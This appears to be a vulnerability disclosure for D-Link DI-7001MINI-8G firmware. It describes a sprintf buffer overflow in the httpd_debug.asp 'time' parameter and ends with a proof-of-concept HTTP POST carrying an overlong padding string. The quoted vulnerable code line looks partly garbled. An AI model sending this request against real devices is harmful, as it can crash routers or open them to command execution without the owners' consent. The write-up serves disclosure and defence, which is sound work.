# Information



**Vendor of the products:**   D-Link

**Vendor's website:** [D-Link | Welcome](https://www.dlink.com.cn/)

**Affected products:** DI-7001MINI-8G

**Affected firmware version:** <=19.09.19A1

**Firmware download address:** https://www.dlink.com.cn/techsupport/download.ashx?file=7777



# Overview

A critical buffer overflow vulnerability has been identified in D-Link's DI-7001MINI-8G device. This flaw exists within the handling of HTTP POST requests to the `httpd_debug.asp` endpoint. By sending a specially crafted, overly long parameter value, a remote attacker can overflow a fixed-size buffer in the `sprintf` function, as demonstrated in the vulnerable code snippet: `sprintf(_ret:0_msg:_ok__, "echo \"httpd_debug time %s\" >/dev/console", parm);`. Successful exploitation can lead to a denial of service (DoS) condition or, under certain circumstances, arbitrary command execution.

# Vulnerability details

The API for invoking the function

![image-20260508143620120](C:\Users\九\Desktop\homework\CVE\dlink-DI-7001MINI-8G-vuln\images\image-20260508143620120.png)

The `time` parameter is user-controllable and lacks any subsequent length validation. It is directly concatenated using `sprintf`, resulting in a buffer overflow.

![image-20260508143824373](C:\Users\九\Desktop\homework\CVE\dlink-DI-7001MINI-8G-vuln\images\image-20260508143824373.png)

# POC

```
POST /httpd_debug.asp HTTP/1.1
Host: 192.168.0.1
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:143.0) Gecko/20100101 Firefox/143.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Connection: close
Cookie: wysLanguage=CN; userid=admin; gw_userid=admin,gw_passwd=E3A7F1B4C8D2E5F7A0B3C6D9E1F4A7B2
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 276

time=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb
```

![123](C:\Users\九\Desktop\homework\CVE\dlink-DI-7001MINI-8G-vuln\images\123.png)

